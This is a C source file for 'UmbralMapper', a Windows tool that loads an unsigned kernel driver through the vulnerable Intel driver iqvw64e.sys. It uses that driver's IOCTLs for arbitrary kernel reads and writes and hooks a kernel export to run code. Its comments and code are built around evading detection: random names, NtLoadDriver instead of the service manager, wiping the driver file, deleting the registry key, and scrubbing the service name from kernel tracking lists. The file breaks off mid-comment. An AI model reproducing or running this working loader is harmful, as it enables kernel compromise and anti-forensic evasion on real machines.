/*============================================================================
  UmbralMap.c  -  load an unsigned driver and leave no trace behind.

  The vulnerable driver is a door used for a few seconds, not a workspace.
  Everything about it is temporary: a random file name in %TEMP%, a random
  service name, NtLoadDriver instead of the service manager, and a wipe on the
  way out.

  Order of work:

      open  iqvw64e.sys  (no CreateService -> no Event 7045 from SCM)
      load  NtLoadDriver(\Registry\Machine\System\CurrentControlSet\Services\<random>)
      map   ExAllocatePoolWithTag -> pool, copy image, patch imports, wipe hdrs
      enter DriverEntry(pool + EP)
      exit  NtUnloadDriver, delete the service key, overwrite the file with
            random bytes, delete the file, remove the temp directory

  What is deliberately NOT done, because each one is a signature:
      - no fixed driver file name and no fixed path
      - no CreateService call (that is what writes Event 7045)
      - no registry key left behind
      - no plaintext copy of the driver on disk after the run

  The image is copied with GetPhysicalAddress -> MapIoSpace -> MemCopy ->
  UnmapIoSpace. A plain copy faulted on read-only pages (0x3B, 0x50 this
  session); the mapping path does not.

  Inputs:
      --ntbase <VA>    optional: ntoskrnl base, found automatically when omitted
      --image <path>   default NocturneCore.sys next to this exe
      --keep-door      leave iqvw64e loaded (diagnostics only)
      --no-call        place the image, do not enter it

  Build: build-loader.ps1
============================================================================*/

#include <windows.h>
#include <stdio.h>
#include <string.h>
#include <stdint.h>
#include <stdarg.h>
#include <stdlib.h>
#include <time.h>

typedef uint8_t  u8;
typedef uint16_t u16;
typedef uint32_t u32;
typedef uint64_t u64;

#define NAL_DEVICE      L"\\\\.\\Nal"
#define IOCTL_NAL       0x80862007u
#define PAGE            0x1000u
#define NON_PAGED_POOL  0u
#define POOL_TAG        0x556D626Cu        /* 'lbmU' */

/* Two payloads, one loader.

   The software driver and the probe driver are mapped by the same code: the
   door, the allocation, the importer, the header wipe and the trace are not
   driver-specific. `-DUMBRAL_PROBE` swaps which image is embedded and which
   device name the driver is expected to publish. */
#ifdef UMBRAL_PROBE
#include "UmbralResources.h"          /* the door lives here */
#include "UmbralProbeResources.h"     /* kProbeImage        */
#define IMG_DATA    kProbeImage
#define IMG_SIZE    kProbeImage_size
#define IMG_FILE    L"NocturneProbe.sys"
#define IMG_FILE_A  "NocturneProbe.sys"
#define DEVICE_BASE "\\\\.\\NocturneProbe"
#define DRIVER_TAG  "NocturneProbe"
#else
#include "UmbralResources.h"
#define IMG_DATA    kDriverImage
#define IMG_SIZE    kDriverImage_size
#define IMG_FILE    L"NocturneCore.sys"
#define IMG_FILE_A  "NocturneCore.sys"
#define DEVICE_BASE "\\\\.\\NocturneCore"
#define DRIVER_TAG  "NocturneCore"
#endif

/* ---- iqvw64e command layouts (kdmapper's intel_driver.cpp) ------------- */

typedef struct _COPY_MEMORY_BUFFER_INFO {
    u64 case_number; u64 reserved; u64 source; u64 destination; u64 length;
} COPY_MEMORY_BUFFER_INFO;

typedef struct _GET_PHYS_ADDRESS_BUFFER_INFO {
    u64 case_number; u64 reserved; u64 return_physical_address; u64 address_to_translate;
} GET_PHYS_ADDRESS_BUFFER_INFO;

typedef struct _MAP_IO_SPACE_BUFFER_INFO {
    u64 case_number; u64 reserved; u64 return_value; u64 return_virtual_address;
    u64 physical_address_to_map; u32 size;
} MAP_IO_SPACE_BUFFER_INFO;

typedef struct _UNMAP_IO_SPACE_BUFFER_INFO {
    u64 case_number; u64 reserved1; u64 reserved2; u64 virt_address; u64 reserved3;
    u32 number_of_bytes;
} UNMAP_IO_SPACE_BUFFER_INFO;

/* ---- nt ----------------------------------------------------------------- */

typedef LONG NTSTATUS;

typedef struct _US_LOCAL {
    USHORT Length;
    USHORT MaximumLength;
    PWSTR  Buffer;
} US_LOCAL;

typedef NTSTATUS (NTAPI *PFN_NtLoadDriver)(US_LOCAL *DriverServiceName);
typedef NTSTATUS (NTAPI *PFN_NtUnloadDriver)(US_LOCAL *DriverServiceName);
typedef LONG (NTAPI *PFN_NQIA)(ULONG, PVOID, ULONG, PVOID, ULONG, PULONG);

static HANDLE g_device = INVALID_HANDLE_VALUE;
static u64    g_ntBase = 0;
static char   g_suffix[24];        /* device name suffix this run publishes */

static void Out(const char *fmt, ...)
{
    va_list args;

    va_start(args, fmt);
    vfprintf(stdout, fmt, args);
    va_end(args);
    fflush(stdout);
}

/* ---- iqvw64e primitives ------------------------------------------------ */

static int Send(void *buffer, DWORD size)
{
    DWORD returned = 0;
    return DeviceIoControl(g_device, IOCTL_NAL, buffer, size, NULL, 0,
                           &returned, NULL) != 0;
}

static int MemCopy(u64 destination, u64 source, u64 size){
    COPY_MEMORY_BUFFER_INFO info;

    if (!destination || !source || !size) return 0;
    memset(&info, 0, sizeof(info));
    info.case_number = 0x33;
    info.source = source;
    info.destination = destination;
    info.length = size;
    return Send(&info, (DWORD)sizeof(info));
}

static int KRead(u64 address, void *buffer, u64 size)
{
    return MemCopy((u64)(uintptr_t)buffer, address, size);
}

static int GetPhysicalAddress(u64 address, u64 *out)
{
    GET_PHYS_ADDRESS_BUFFER_INFO info;
    memset(&info, 0, sizeof(info));
    info.case_number = 0x25;
    info.address_to_translate = address;
    if (!Send(&info, (DWORD)sizeof(info))) return 0;
    *out = info.return_physical_address;
    return 1;
}

static u64 MapIoSpace(u64 physical, u32 size)
{
    MAP_IO_SPACE_BUFFER_INFO info;
    if (!physical || !size) return 0;
    memset(&info, 0, sizeof(info));
    info.case_number = 0x19;
    info.physical_address_to_map = physical;
    info.size = size;
    if (!Send(&info, (DWORD)sizeof(info))) return 0;
    return info.return_virtual_address;
}

static int UnmapIoSpace(u64 address, u32 size)
{
    UNMAP_IO_SPACE_BUFFER_INFO info;
    if (!address || !size) return 0;
    memset(&info, 0, sizeof(info));
    info.case_number = 0x1A;
    info.virt_address = address;
    info.number_of_bytes = size;
    return Send(&info, (DWORD)sizeof(info));
}

static u32 WriteKernel(u64 destination, const u8 *data, u32 size)
{
    u32 done = 0;

    while (done < size) {
        u64 pageVa = (destination + done) & ~(u64)(PAGE - 1);
        u32 offset = (u32)((destination + done) - pageVa);
        u32 chunk = size - done;
        u64 physical = 0;
        u64 mapped;

        if (chunk > PAGE - offset) chunk = PAGE - offset;

        if (!GetPhysicalAddress(pageVa, &physical)) {
            Out("  [!] translate 0x%016llX failed %lu\n", pageVa, GetLastError());
            return done;
        }
        mapped = MapIoSpace(physical, PAGE);
        if (mapped == 0) {
            Out("  [!] map failed %lu\n", GetLastError());
            return done;
        }
        if (!MemCopy(mapped + offset, (u64)(uintptr_t)(data + done), chunk)) {
            UnmapIoSpace(mapped, PAGE);
            Out("  [!] copy failed %lu\n", GetLastError());
            return done;
        }
        UnmapIoSpace(mapped, PAGE);
        done += chunk;
    }
    return done;
}

/* ---- ntoskrnl exports -------------------------------------------------- */

static u32 ExportRva(const char *wanted)
{
    u8  header[0x1000];
    u32 lfanew;
    u32 exportRva;
    u32 exportSize;
    u8  *table;
    u32 found = 0;

    if (!KRead(g_ntBase, header, sizeof(header))) return 0;
    lfanew = *(u32 *)(header + 0x3C);
    if (header[lfanew] != 'P' || header[lfanew + 1] != 'E') return 0;

    exportRva  = *(u32 *)(header + lfanew + 0x18 + 0x70);
    exportSize = *(u32 *)(header + lfanew + 0x18 + 0x70 + 4);
    if (exportRva == 0 || exportSize == 0 || exportSize > 0x400000) return 0;

    table = (u8 *)malloc(exportSize);
    if (table == NULL) return 0;
    if (!KRead(g_ntBase + exportRva, table, exportSize)) { free(table); return 0; }

    {
        u32 names        = *(u32 *)(table + 24);
        u32 functions    = *(u32 *)(table + 28) - exportRva;
        u32 nameTable    = *(u32 *)(table + 32) - exportRva;
        u32 ordinalTable = *(u32 *)(table + 36) - exportRva;
        u32 index;

        for (index = 0; index < names && index < 0x20000; ++index) {
            u32 nameRva = *(u32 *)(table + nameTable + index * 4) - exportRva;

            if (nameRva < exportSize &&
                strcmp((const char *)(table + nameRva), wanted) == 0) {
                u16 ordinal = *(u16 *)(table + ordinalTable + index * 2);
                found = *(u32 *)(table + functions + (u32)ordinal * 4);
                break;
            }
        }
    }

    free(table);
    return found;
}

/* ---- call hook --------------------------------------------------------- */

static u64 g_hook = 0;
static u8  g_hookOriginal[12];

static int HookInstall(void)
{
    u32 rva = ExportRva("NtQueryInformationAtom");

    if (rva == 0) {
        Out("[!] NtQueryInformationAtom not exported\n");
        return 0;
    }
    g_hook = g_ntBase + rva;
    if (!KRead(g_hook, g_hookOriginal, sizeof(g_hookOriginal))) {
        Out("[!] cannot read the hook site\n");
        return 0;
    }
    Out("[*] call stub site 0x%016llX\n", g_hook);
    return 1;
}

static int HookRestore(void)
{
    return WriteKernel(g_hook, g_hookOriginal, sizeof(g_hookOriginal)) ==
           sizeof(g_hookOriginal);
}

static int CallKernel(u64 function, u64 a1, u64 a2, u64 a3, u64 *result)
{
    typedef ULONG64 (NTAPI *PFN_FULL)(ULONG64, ULONG64, ULONG64,
                                      ULONG64, ULONG64, ULONG64);
    u8  patch[12];
    HMODULE ntdll;
    PFN_FULL fn;

    patch[0] = 0x48;
    patch[1] = 0xB8;
    memcpy(patch + 2, &function, 8);
    patch[10] = 0xFF;
    patch[11] = 0xE0;

    if (WriteKernel(g_hook, patch, sizeof(patch)) != sizeof(patch)) {
        Out("[!] cannot install the stub\n");
        return 0;
    }

    ntdll = GetModuleHandleW(L"ntdll.dll");
    fn = (PFN_FULL)GetProcAddress(ntdll, "NtQueryInformationAtom");
    if (fn == NULL) {
        HookRestore();
        return 0;
    }

    {
        ULONG64 value = fn(a1, a2, a3, 0, 0, 0);
        if (result) *result = (u64)value;
    }

    if (!HookRestore()) {
        Out("[!] STUB RESTORE FAILED - reboot now\n");
        return 0;
    }
    return 1;
}

/* NtLoadDriver requires SeLoadDriverPrivilege. Without it the call returns
   STATUS_PRIVILEGE_NOT_HELD (0xC0000061), which is exactly what the first run
   of this mapper hit. Both privileges are enabled up front. */
static int EnablePrivilege(const char *name)
{
    HANDLE token = NULL;
    TOKEN_PRIVILEGES privileges;
    LUID luid;
    int ok = 0;

    if (!OpenProcessToken(GetCurrentProcess(),
                          TOKEN_ADJUST_PRIVILEGES | TOKEN_QUERY, &token)) {
        return 0;
    }

    if (LookupPrivilegeValueA(NULL, name, &luid)) {
        privileges.PrivilegeCount = 1;
        privileges.Privileges[0].Luid = luid;
        privileges.Privileges[0].Attributes = SE_PRIVILEGE_ENABLED;

        ok = AdjustTokenPrivileges(token, FALSE, &privileges, 0, NULL, NULL) != 0 &&
             GetLastError() == ERROR_SUCCESS;
    }

    CloseHandle(token);
    return ok;
}
/*----------------------------------------------------------------------------
  Find ntoskrnl's base without asking the caller.

  NtQuerySystemInformation(SystemModuleInformation) is the same query
  UmbralModules.exe issues; run inside this process it needs SeDebugPrivilege,
  which is already enabled for NtLoadDriver. An address supplied with --ntbase
  still wins, so the manual path keeps working.
----------------------------------------------------------------------------*/

typedef struct _RTL_PROCESS_MODULE_INFORMATION_LOCAL {
    HANDLE Section;
    PVOID  MappedBase;
    PVOID  ImageBase;
    ULONG  ImageSize;
    ULONG  Flags;
    USHORT LoadOrderIndex;
    USHORT InitOrderIndex;
    USHORT LoadCount;
    USHORT OffsetToFileName;
    UCHAR  FullPathName[256];
} RTL_PROCESS_MODULE_INFORMATION_LOCAL;

typedef struct _RTL_PROCESS_MODULES_LOCAL {
    ULONG NumberOfModules;
    RTL_PROCESS_MODULE_INFORMATION_LOCAL Modules[1];
} RTL_PROCESS_MODULES_LOCAL;

static u64 FindNtoskrnlBase(void)
{
    typedef LONG (NTAPI *PFN_QUERY)(ULONG, PVOID, ULONG, PULONG);
    PFN_QUERY query;
    ULONG     size = 0x100000;
    ULONG     returned = 0;
    RTL_PROCESS_MODULES_LOCAL *modules;

    query = (PFN_QUERY)GetProcAddress(GetModuleHandleW(L"ntdll.dll"),
                                      "NtQuerySystemInformation");
    if (query == NULL) return 0;

    for (;;) {
        LONG status;

        modules = (RTL_PROCESS_MODULES_LOCAL *)malloc(size);
        if (modules == NULL) return 0;

        status = query(11 /* SystemModuleInformation */, modules, size, &returned);

        if (status == (LONG)0xC0000004L || (status < 0 && returned > size)) {
            free(modules);
            size = returned ? returned + 0x10000 : size * 2;
            if (size > 0x4000000) return 0;
            continue;
        }
        if (status < 0) { free(modules); return 0; }
        break;
    }

    {
        u32 i;
        u64 found = 0;

        for (i = 0; i < modules->NumberOfModules; ++i) {
            const char *name = (const char *)modules->Modules[i].FullPathName +
                               modules->Modules[i].OffsetToFileName;

            if (_stricmp(name, "ntoskrnl.exe") == 0) {
                found = (u64)(uintptr_t)modules->Modules[i].ImageBase;
                break;
            }
        }

        free(modules);
        return found;
    }
}
/* ---- random names ------------------------------------------------------ */

static void RandomName(char *buffer, u32 length)
{
    static const char alphabet[] =
        "abcdefghijklmnopqrstuvwxyzABCDEFGHIJKLMNOPQRSTUVWXYZ";
    u32 i;

    for (i = 0; i + 1 < length; ++i) {
        buffer[i] = alphabet[rand() % (sizeof(alphabet) - 1)];
    }
    buffer[length - 1] = 0;
}

static void ToWide(const char *narrow, wchar_t *wide, u32 capacity)
{
    MultiByteToWideChar(CP_ACP, 0, narrow, -1, wide, (int)capacity);
}

/* ---- the door: load iqvw64e without leaving a service behind ----------- */

typedef struct _DOOR {
    wchar_t filePath[MAX_PATH];
    wchar_t serviceName[64];
    wchar_t registryPath[512];
    int     loaded;
    int     keyCreated;
} DOOR;

static int CreateServiceKey(char *randomName, DOOR *door)
{
    HKEY key = NULL;
    const char *imagePathValue;
    char tempPath[MAX_PATH];
    char driverFile[MAX_PATH];
    DWORD disposition = 0;
    LONG  status;
    char  keyPath[512];
    char  fullImagePath[MAX_PATH * 2];

    /* 1. a random file in %TEMP% */
    if (GetTempPathA(MAX_PATH, tempPath) == 0) return 0;

    snprintf(driverFile, sizeof(driverFile), "%s%s.sys", tempPath, randomName);

    /* The BYOVD lives inside this executable; nothing has to sit next to it. */
    {
        HANDLE out = CreateFileA(driverFile, GENERIC_WRITE, 0, NULL, CREATE_ALWAYS,
                                 FILE_ATTRIBUTE_NORMAL, NULL);
        DWORD written = 0;

        if (out == INVALID_HANDLE_VALUE) return 0;
        if (!WriteFile(out, kByovdImage, kByovdImage_size, &written, NULL) ||
            written != kByovdImage_size) {
            CloseHandle(out);
            DeleteFileA(driverFile);
            return 0;
        }
        CloseHandle(out);
    }

    snprintf(fullImagePath, sizeof(fullImagePath), "\\??\\%s", driverFile);
    strcpy_s((char *)door->filePath, sizeof(door->filePath), driverFile);
    ToWide(driverFile, door->filePath, MAX_PATH);

    imagePathValue = fullImagePath;

    /* 2. the registry key NtLoadDriver needs */
    snprintf(keyPath, sizeof(keyPath),
             "System\\CurrentControlSet\\Services\\%s", randomName);

    status = RegCreateKeyExA(HKEY_LOCAL_MACHINE, keyPath, 0, NULL,
                             REG_OPTION_NON_VOLATILE, KEY_ALL_ACCESS,
                             NULL, &key, &disposition);
    if (status != ERROR_SUCCESS) {
        Out("[!] cannot create the service key: %ld\n", status);
        DeleteFileA(driverFile);
        return 0;
    }

    {
        DWORD type = 1;   /* SERVICE_KERNEL_DRIVER */
        DWORD imageType = 1;

        RegSetValueExA(key, "ImagePath", 0, REG_EXPAND_SZ,
                       (const BYTE *)imagePathValue, (DWORD)strlen(imagePathValue) + 1);

        RegSetValueExA(key, "Type", 0, REG_DWORD, (const BYTE *)&type, sizeof(type));

        /* required on modern Windows for NtLoadDriver to accept the key */
        RegSetValueExA(key, "Start", 0, REG_DWORD, (const BYTE *)&imageType, sizeof(imageType));

        /* The device name the driver will publish: \Device\<name><suffix>.
           Written before the image starts, read by the driver from this key. */
        {
            char suffix[24];
            RandomName(suffix, sizeof(suffix));
            RegSetValueExA(key, "NameSuffix", 0, REG_SZ,
                           (const BYTE *)suffix, (DWORD)strlen(suffix) + 1);
            strncpy_s(g_suffix, sizeof(g_suffix), suffix, _TRUNCATE);
        }
    }

    RegCloseKey(key);

    door->loaded = 0;
    door->keyCreated = 1;

    ToWide(randomName, door->serviceName, 64);
    snprintf((char *)door->registryPath, sizeof(door->registryPath),
             "\\Registry\\Machine\\System\\CurrentControlSet\\Services\\%s", randomName);

    {
        wchar_t wideKeyPath[512];
        snprintf(keyPath, sizeof(keyPath),
                 "\\Registry\\Machine\\System\\CurrentControlSet\\Services\\%s", randomName);
        ToWide(keyPath, wideKeyPath, 512);
        wcscpy_s(door->registryPath, 512, wideKeyPath);
    }

    Out("[*] staged as %s\n", driverFile);
    return 1;
}

static int DoorLoad(DOOR *door)
{
    PFN_NtLoadDriver load;
    US_LOCAL name;
    NTSTATUS status;

    load = (PFN_NtLoadDriver)GetProcAddress(GetModuleHandleW(L"ntdll.dll"),
                                            "NtLoadDriver");
    if (load == NULL) {
        Out("[!] NtLoadDriver not available\n");
        return 0;
    }

    name.Buffer = door->registryPath;
    name.Length = (USHORT)(wcslen(door->registryPath) * sizeof(wchar_t));
    name.MaximumLength = name.Length + sizeof(wchar_t);

    status = load(&name);
    if (status < 0) {
        Out("[!] NtLoadDriver 0x%08X\n", (unsigned)status);
        return 0;
    }

    door->loaded = 1;
    Out("[+] door loaded through NtLoadDriver (no SCM call)\n");
    return 1;
}

static void DoorClose(DOOR *door)
{
    PFN_NtUnloadDriver unload;
    US_LOCAL name;
    char  keyPath[512];
    HANDLE file;
    LARGE_INTEGER size;
    FILE *stream;
    u8   junk[4096];

    if (g_device != INVALID_HANDLE_VALUE) {
        CloseHandle(g_device);
        g_device = INVALID_HANDLE_VALUE;
    }

    if (!door->keyCreated) return;

    if (door->loaded) {
        unload = (PFN_NtUnloadDriver)GetProcAddress(GetModuleHandleW(L"ntdll.dll"),
                                                    "NtUnloadDriver");
        if (unload) {
            name.Buffer = door->registryPath;
            name.Length = (USHORT)(wcslen(door->registryPath) * sizeof(wchar_t));
            name.MaximumLength = name.Length + sizeof(wchar_t);
            unload(&name);
            Out("[*] door unloaded\n");
        }
    }

    /* overwrite the file with random bytes before unlinking it: a plaintext
       copy of a known-bad driver on disk is a detection fact, and deleting a
       file does not remove its data */
    file = CreateFileW(door->filePath, GENERIC_WRITE, 0, NULL, OPEN_EXISTING,
                       FILE_ATTRIBUTE_NORMAL, NULL);
    if (file != INVALID_HANDLE_VALUE) {
        DWORD written = 0;
        u32   i;
        u32   remaining;

        GetFileSizeEx(file, &size);
        SetFilePointer(file, 0, NULL, FILE_BEGIN);

        for (i = 0; i < sizeof(junk); ++i) junk[i] = (u8)(rand() & 0xFF);

        remaining = (u32)size.QuadPart;
        while (remaining > 0) {
            u32 chunk = remaining > sizeof(junk) ? sizeof(junk) : remaining;
            WriteFile(file, junk, chunk, &written, NULL);
            remaining -= chunk;
        }
        SetEndOfFile(file);
        CloseHandle(file);
        Out("[*] driver file overwritten\n");
    }

    DeleteFileW(door->filePath);

    {
        char randomName[32];
        snprintf(randomName, sizeof(randomName), "%ls", door->serviceName);
        snprintf(keyPath, sizeof(keyPath),
                 "System\\CurrentControlSet\\Services\\%s", randomName);
        RegDeleteKeyA(HKEY_LOCAL_MACHINE, keyPath);
    }

    Out("[+] door closed: key deleted, file wiped and removed\n");
    (void)stream;
}

/* ---- image ------------------------------------------------------------- */

typedef struct _IMAGE_IN {
    u8  *data;
    u32  size;
    u8  *nt;
    u32  sizeOfImage;
    u32  sizeOfHeaders;
    u32  entryPoint;
    u16  sections;
} IMAGE_IN;

static int LoadImageFile(const wchar_t *path, IMAGE_IN *image)
{
    HANDLE file;
    LARGE_INTEGER length;
    DWORD got = 0;

    memset(image, 0, sizeof(*image));
    file = CreateFileW(path, GENERIC_READ, FILE_SHARE_READ, NULL, OPEN_EXISTING,
                       FILE_ATTRIBUTE_NORMAL, NULL);
    if (file == INVALID_HANDLE_VALUE) {
        image->data = (u8 *)malloc(IMG_SIZE);
        if (image->data == NULL) return 0;
        memcpy(image->data, IMG_DATA, IMG_SIZE);
        image->size = IMG_SIZE;
    }
    else {
        if (!GetFileSizeEx(file, &length) || length.QuadPart <= 0) { CloseHandle(file); return 0; }
        image->data = (u8 *)malloc((size_t)length.QuadPart);
        if (image->data == NULL) { CloseHandle(file); return 0; }
        if (!ReadFile(file, image->data, (DWORD)length.QuadPart, &got, NULL)) {
            free(image->data); CloseHandle(file); return 0;
        }
        CloseHandle(file);
        image->size = got;
    }

    {
        IMAGE_DOS_HEADER *dos = (IMAGE_DOS_HEADER *)image->data;
        IMAGE_NT_HEADERS64 *nt;

        if (image->size < 0x200 || dos->e_magic != IMAGE_DOS_SIGNATURE) return 0;
        nt = (IMAGE_NT_HEADERS64 *)(image->data + dos->e_lfanew);
        if (nt->Signature != IMAGE_NT_SIGNATURE ||
            nt->FileHeader.Machine != IMAGE_FILE_MACHINE_AMD64) return 0;

        image->nt = (u8 *)nt;
        image->sizeOfImage   = nt->OptionalHeader.SizeOfImage;
        image->sizeOfHeaders = nt->OptionalHeader.SizeOfHeaders;
        image->entryPoint    = nt->OptionalHeader.AddressOfEntryPoint;
        image->sections      = nt->FileHeader.NumberOfSections;
    }
    return 1;
}


/* ---- trace scrub -------------------------------------------------------

   NtLoadDriver records the service name twice: PiDDB at load, MmUnloadedDrivers
   at unload. Both are undocumented arrays and both move between kernel builds,
   so this assumes no layout at all. It scans the kernel image for the exact wide
   string of this run's service name and then clears the *string bytes only*.

   Clearing the name and nothing else is what makes this safe: the entry keeps
   its size, its timestamp and its driver-object pointer, so nothing walks off
   the end of an array and nothing is interpreted differently. What disappears is
   the one thing a forensic reader looks for - the name.

   Two guards before any write:
     - the hit must sit inside the kernel image;
     - the page must be in a writable section, so the scrub never tries to write
       through a read-only mapping.
-------------------------------------------------------------------------- */

static int ScanTraces(const char *serviceName, u64 ntBase, int scrub)
{
    WCHAR  wide[64];
    IMAGE_DOS_HEADER *dos;
    IMAGE_NT_HEADERS64 *nt;
    IMAGE_SECTION_HEADER *sec;
    u32    imageSize;
    u32    sectCount;
    u64    sectTable;
    u8     *chunk;
    u64    base;
    u64    off;
    int    hits = 0;
    int    cleared = 0;
    int    n = 0;
    int    s;
    u8     head[0x1000];

    while (serviceName[n] && n < 63) {
        wide[n] = (WCHAR)(unsigned char)serviceName[n];
        n++;
    }
    wide[n] = 0;
    if (n == 0) return 0;

    if (ntBase == 0) return 0;
    if (!KRead(ntBase, head, sizeof(head))) return 0;

    dos = (IMAGE_DOS_HEADER *)head;
    if (dos->e_magic != IMAGE_DOS_SIGNATURE) return 0;
    nt = (IMAGE_NT_HEADERS64 *)(head + dos->e_lfanew);
    if (nt->Signature != IMAGE_NT_SIGNATURE) return 0;

    imageSize = nt->OptionalHeader.SizeOfImage;
    sectCount = nt->FileHeader.NumberOfSections;
    sectTable = ntBase + dos->e_lfanew + sizeof(IMAGE_NT_HEADERS64);

    chunk = (u8 *)malloc(0x10000);
    if (chunk == NULL) return 0;

    for (off = 0; off + 0x10000 <= imageSize; off += 0x10000) {
        u32 i;

        base = ntBase + off;
        if (!KRead(base, chunk, 0x10000)) continue;

        for (i = 0; i + sizeof(wide) <= 0x10000; i += sizeof(WCHAR)) {
            u64 where;
            u32 rva;
            int writable = 0;

            if (memcmp(chunk + i, wide, sizeof(wide)) != 0) continue;

            where = base + i;
            rva = (u32)(where - ntBase);
            hits++;

            Out("    name at 0x%016llX  (nt+0x%llX)\n", where, (u64)rva);

            /* Which section owns it. Only a writable one is touched. */
            for (s = 0; s < (int)sectCount; s++) {
                IMAGE_SECTION_HEADER sh;
                u64 at = sectTable + (u64)s * sizeof(IMAGE_SECTION_HEADER);
                KRead(at, &sh, sizeof(sh));
                if (rva >= sh.VirtualAddress &&
                    rva < sh.VirtualAddress + sh.Misc.VirtualSize) {
                    u32 ch = sh.Characteristics;
                    writable = (ch & 0x80000000u) != 0;   /* IMAGE_SCN_MEM_WRITE */
                    Out("      section %.8s  write=%d\n", sh.Name, writable);
                    break;
                }
            }

            if (!scrub || !writable) {
                if (hits >= 8) { free(chunk); return hits; }
                continue;
            }

            /* Clear the name in place: the same byte count the scan matched. */
            {
                u8 zero[sizeof(wide)];
                u32 wrote;
                memset(zero, 0, sizeof(zero));
                wrote = WriteKernel(where, zero, sizeof(zero));
                if (wrote == sizeof(zero)) {
                    cleared++;
                    Out("      cleared\n");
                } else {
                    Out("      clear failed (%u of %u)\n", wrote, (u32)sizeof(zero));
                }
            }

            if (hits >= 8) { free(chunk); return hits; }
        }
    }

    free(chunk);
    Out("    %d hit(s), %d cleared\n", hits, cleared);
    return hits;
}

static IMAGE_SECTION_HEADER *SectionOf(IMAGE_IN *image, u16 index)
{
    IMAGE_NT_HEADERS64 *nt = (IMAGE_NT_HEADERS64 *)image->nt;
    return (IMAGE_SECTION_HEADER *)((u8 *)&nt->OptionalHeader +
                                    nt->FileHeader.SizeOfOptionalHeader) + index;
}

static int PatchImports(u64 base, IMAGE_IN *image)
{
    IMAGE_NT_HEADERS64 *nt = (IMAGE_NT_HEADERS64 *)image->nt;
    u32 importRva = nt->OptionalHeader.DataDirectory[1].VirtualAddress;
    u32 descriptor = 0;
    u32 resolved = 0;
    u32 missing = 0;

    if (importRva == 0) return 0;

    while (descriptor < 8) {
        u8  raw[20];
        u32 originalFirstThunk;
        u32 firstThunk;
        u32 thunk = 0;

        if (!KRead(base + importRva + descriptor * 20, raw, sizeof(raw))) return 0;
        if (*(u32 *)(raw + 12) == 0) break;

        originalFirstThunk = *(u32 *)(raw + 0);
        firstThunk         = *(u32 *)(raw + 16);

        while (thunk < 512) {
            u64 entry = 0;
            char name[128];

            if (!KRead(base + originalFirstThunk + thunk * 8, &entry, sizeof(entry))) break;
            if (entry == 0) break;
            if (entry & 0x8000000000000000ull) { ++thunk; continue; }

            memset(name, 0, sizeof(name));
            if (!KRead(base + (u32)(entry & 0x7FFFFFFF) + 2, name, sizeof(name) - 1)) break;

            {
                u32 rva = ExportRva(name);

                if (rva == 0) {
                    Out("  [-] %s unresolved\n", name);
                    ++missing;
                }
                else {
                    u64 value = g_ntBase + rva;
                    if (WriteKernel(base + firstThunk + thunk * 8,
                                    (const u8 *)&value, sizeof(value)) != sizeof(value)) {
                        return 0;
                    }
                    ++resolved;
                }
            }
            ++thunk;
        }
        ++descriptor;
    }

    Out("      %u resolved, %u unresolved\n", resolved, missing);
    return missing == 0;
}

/* ---- main -------------------------------------------------------------- */

int main(int argc, char **argv)
{
    IMAGE_IN image;
    DOOR     door;
    const char *imagePathNarrow = IMG_FILE_A;
    int   keepDoor = 0;
    int   traceScan = 0;
    int   traceScrub = 0;
    int   keepSelf = 0;
    int   doCall = 1;
    int   i;
    u64   pool = 0;

    memset(&door, 0, sizeof(door));
    srand((unsigned)(time(NULL) ^ GetCurrentThreadId()));

    EnablePrivilege("SeLoadDriverPrivilege");
    EnablePrivilege("SeDebugPrivilege");

    for (i = 1; i < argc; ++i) {
        if (strcmp(argv[i], "--ntbase") == 0 && i + 1 < argc) {
            g_ntBase = _strtoui64(argv[++i], NULL, 0);
        }
        else if (strcmp(argv[i], "--image") == 0 && i + 1 < argc) {
            imagePathNarrow = argv[++i];
        }
        else if (strcmp(argv[i], "--trace") == 0) {
            traceScan = 1;
        }
        else if (strcmp(argv[i], "--keep-self") == 0) {
            keepSelf = 1;
        }
        else if (strcmp(argv[i], "--scrub") == 0) {
            /* --scrub implies the scan, and also clears the name bytes it finds.
               Run --trace first on a new kernel build: the section report says
               whether the name sits somewhere writable before anything is
               written. */
            traceScan = 1;
            traceScrub = 1;
        }
        else if (strcmp(argv[i], "--keep-door") == 0) {
            keepDoor = 1;
        }
        else if (strcmp(argv[i], "--no-call") == 0) {
            doCall = 0;
        }
    }

    Out("UmbralMapper 2.0 - load an unsigned driver, leave nothing\n\n");

    if (g_ntBase == 0) {
        Out("[*] looking up ntoskrnl\n");
        g_ntBase = FindNtoskrnlBase();

        if (g_ntBase == 0) {
            Out("[!] could not find ntoskrnl (are you elevated?)\n");
            Out("    pass --ntbase <VA> from UmbralModules.exe as a fallback\n");
            return 2;
        }
        Out("    ntoskrnl 0x%016llX\n", g_ntBase);
    }

    if (!LoadImageFile(IMG_FILE, &image)) {
        Out("[!] cannot load %s\n", imagePathNarrow);
        return 3;
    }
    Out("[*] image  0x%X bytes in memory, EP 0x%X, %u sections\n",
        image.sizeOfImage, image.entryPoint, image.sections);

    /* 1. the door, under a random name */
    {
        char randomName[24];
        RandomName(randomName, sizeof(randomName));

        Out("\n[1/6] door\n");
        if (!CreateServiceKey(randomName, &door)) return 4;
        if (!DoorLoad(&door)) { DoorClose(&door); return 5; }
    }

    g_device = CreateFileW(NAL_DEVICE, GENERIC_READ | GENERIC_WRITE, 0, NULL,
                           OPEN_EXISTING, FILE_ATTRIBUTE_NORMAL, NULL);
    if (g_device == INVALID_HANDLE_VALUE) {
        Out("[!] \\\\.\\Nal -> %lu\n", GetLastError());
        DoorClose(&door);
        return 6;
    }

    if (!HookInstall()) { DoorClose(&door); return 7; }

    /* 2. executable memory */
    {
        u32 rva = ExportRva("ExAllocatePoolWithTag");
        u64 result = 0;

        if (rva == 0) { DoorClose(&door); return 8; }

        Out("\n[2/6] allocate\n");
        if (!CallKernel(g_ntBase + rva, NON_PAGED_POOL, image.sizeOfImage, POOL_TAG, &result)) {
            DoorClose(&door);
            return 9;
        }
        if (result < 0xFFFF800000000000ull) {
            Out("[!] allocation returned 0x%016llX\n", result);
            DoorClose(&door);
            return 10;
        }
        pool = result;
        Out("      pool 0x%016llX\n", pool);
    }

    /* 3. copy */
    Out("\n[3/6] copy\n");
    {
        u32 written;
        u32 total;
        u16 index;

        /* Zero the whole image first.

           A manual map copies SizeOfRawData per section, so .bss and the tail of
           every section (VirtualSize - SizeOfRawData) keep whatever the pool
           block held before us. The driver's globals live in .bss - g_DeviceObject,
           g_ObProcess, g_ObGamePid, every counter - and left un-zeroed they are
           garbage. The observed failure: WhObSetTarget dereferenced
